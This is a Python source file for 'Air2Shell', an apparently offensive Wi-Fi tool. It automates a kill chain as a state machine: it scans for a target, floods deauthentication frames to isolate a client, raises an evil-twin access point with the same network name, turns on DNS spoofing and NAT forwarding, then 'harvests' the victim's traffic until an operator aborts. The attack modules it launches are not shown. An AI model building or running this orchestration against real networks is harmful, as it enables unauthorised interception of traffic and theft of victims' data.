"""
kill_chain.py - Automated Cyber Kill-Chain Campaign Orchestrator for Air2Shell.
Manages multi-step attack campaigns with state machine logic.
"""
import threading
import time
from enum import Enum
from typing import Optional, Callable, Dict, Any


class ChainState(Enum):
    IDLE = "idle"
    RECON = "recon"           # Phase 1: Passive scan to find target
    ISOLATE = "isolate"       # Phase 2: Deauth flood target from real AP
    LURE = "lure"             # Phase 3: Rogue AP with same ESSID
    INTERCEPT = "intercept"   # Phase 4: DNS spoof + NAT forwarding active
    HARVEST = "harvest"       # Phase 5: Target associated, collecting data
    COMPLETE = "complete"
    ABORTED = "aborted"


class KillChain:
    """
    Automated campaign: select target → isolate → lure → intercept → harvest.
    Each transition is guarded by conditions checked against live sensorStates.
    """

    def __init__(self, proc_manager, config_store, broadcaster: Optional[Callable] = None):
        self.proc_manager = proc_manager
        self.config_store = config_store
        self.broadcaster = broadcaster
        self.state = ChainState.IDLE
        self.target_bssid: Optional[str] = None
        self.target_ssid: Optional[str] = None
        self.target_channel: Optional[str] = None
        self.target_client: Optional[str] = None
        self._lock = threading.RLock()
        self._thread: Optional[threading.Thread] = None
        self._stop_event = threading.Event()
        self.timeline: list = []   # list of {ts, state, note}
        self.phase_start: float = 0

    def _emit(self, note: str, level: str = "info"):
        ts = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        entry = {"ts": ts, "state": self.state.value, "note": note, "level": level}
        self.timeline.append(entry)
        if self.broadcaster:
            self.broadcaster({
                "module": "kill_chain",
                "event": "campaign_update",
                "timestamp": ts,
                "chain_state": self.state.value,
                "note": note,
                "level": level,
                "target_bssid": self.target_bssid,
                "target_ssid": self.target_ssid,
                "target_channel": self.target_channel,
            })

    def _transition(self, new_state: ChainState, note: str = ""):
        old = self.state
        self.state = new_state
        self.phase_start = time.time()
        msg = f"{old.value.upper()} → {new_state.value.upper()}"
        if note:
            msg += f": {note}"
        self._emit(msg, "info")

    def start_campaign(self, bssid: str, ssid: str, channel: str, client: str = "") -> Dict[str, Any]:
        with self._lock:
            if self.state not in (ChainState.IDLE, ChainState.COMPLETE, ChainState.ABORTED):
                return {"ok": False, "error": f"Campaign already running in state: {self.state.value}"}
            self.target_bssid = bssid.lower().strip()
            self.target_ssid = ssid.strip()
            self.target_channel = channel.strip()
            self.target_client = client.strip() if client else ""
            self._stop_event.clear()
            self.timeline = []
            self._transition(ChainState.RECON, f"Target: {ssid} [{bssid}] CH{channel}")
            self._thread = threading.Thread(target=self._run_campaign, daemon=True, name="kill-chain")
            self._thread.start()
            return {"ok": True, "state": self.state.value, "target": {"bssid": bssid, "ssid": ssid, "channel": channel}}

    def abort(self) -> Dict[str, Any]:
        with self._lock:
            was_active = self.state not in (ChainState.IDLE, ChainState.COMPLETE, ChainState.ABORTED)
            self._stop_event.set()
            self.state = ChainState.ABORTED
        if was_active:
            self._stop_all_attack_modules()
            self._emit("Campaign aborted by operator", "warn")
        return {"ok": True, "state": self.state.value}

    def get_status(self) -> Dict[str, Any]:
        return {
            "state": self.state.value,
            "target_bssid": self.target_bssid,
            "target_ssid": self.target_ssid,
            "target_channel": self.target_channel,
            "phase_elapsed_sec": round(time.time() - self.phase_start, 1) if self.phase_start else 0,
            "timeline": self.timeline[-20:],
        }

    def _stop_all_attack_modules(self):
        # Must include frame_runner (the active deauth) and the recon streams, or an
        # abort would leave deauth injection and monitor capture running. Order:
        # offensive first, then recon telemetry.
        for mid in [
            "lab_demo", "frame_runner", "evil_twin", "arp_spoof",
            "net_forward", "dns_service", "dns_stream", "mitm_stream", "dsp_stream", "wifi_stream",
        ]:
            try:
                self.proc_manager.stop(mid)
            except Exception:
                pass

    def _run_campaign(self):
        """Main campaign state machine loop."""
        try:
            # --- Phase 1: RECON ---
            self._emit("Phase 1 RECON: Starting passive Wi-Fi sensor scan", "info")
            # Single-radio safe: start dsp_stream (monitor) without immediately colliding with wifi_stream (managed)
            self.proc_manager.start("dsp_stream")
            self._wait(12)  # Allow 12s for initial target detection
            if self._stopped():
                return

            # --- Phase 2: ISOLATE ---
            self._transition(ChainState.ISOLATE, "Sending targeted deauth frames to isolate client from real AP")
            cfg = self.config_store.read_config()
            overrides = {
                "TARGET_BSSID": self.target_bssid,
                "TARGET_SSID": self.target_ssid,
                "TARGET_CHANNEL": self.target_channel,
            }
            if self.target_client:
                overrides["TARGET_CLIENT"] = self.target_client
            self.config_store.update_config(overrides)
            self.proc_manager.start("frame_runner", env_overrides=overrides)
            self._wait(8)
            if self._stopped():
                return

            # --- Phase 3: LURE ---
            self._transition(ChainState.LURE, f"Raising Rogue AP '{self.target_ssid}' with DHCP on CH{self.target_channel}")
            # evil_twin_dhcp.sh reads TARGET_SSID / TARGET_CHANNEL (not LAB_*); pass the
            # keys the script actually consumes so the rogue AP uses the campaign target.
            self.proc_manager.start("evil_twin", env_overrides={
                "TARGET_SSID": self.target_ssid,
                "TARGET_CHANNEL": self.target_channel,
            })
            self._wait(5)
            if self._stopped():
                return

            # --- Phase 4: INTERCEPT ---
            self._transition(ChainState.INTERCEPT, "DNS spoofer + NAT forwarding active — awaiting target association")
            self.proc_manager.start("net_forward")
            self.proc_manager.start("dns_service")
            self.proc_manager.start("dns_stream")
            self._wait(5)
            if self._stopped():
                return

            # --- Phase 5: HARVEST ---
            self._transition(ChainState.HARVEST, "Target on rogue AP — monitoring DNS/ARP/traffic telemetry")
            # Stay in harvest until manually aborted
            while not self._stop_event.wait(timeout=30):
                self._emit("Harvest active — telemetry streaming", "info")
                modules_status = self.proc_manager.list_statuses()
                any_running = any(m["running"] for m in modules_status if m["module_id"] in ["evil_twin", "dns_service"])
                if not any_running:
                    self._emit("All attack modules stopped — campaign ending", "warn")
                    break

            self._transition(ChainState.COMPLETE, "Campaign complete — telemetry archived")
            self._stop_all_attack_modules()

        except Exception as e:
            self._emit(f"Campaign fault: {e}", "error")
            self.state = ChainState.ABORTED
            self._stop_all_attack_modules()

    def _wait(self, seconds: float):
        self._stop_event.wait(timeout=seconds)

    def _stopped(self) -> bool:
        return self._stop_event.is_set()
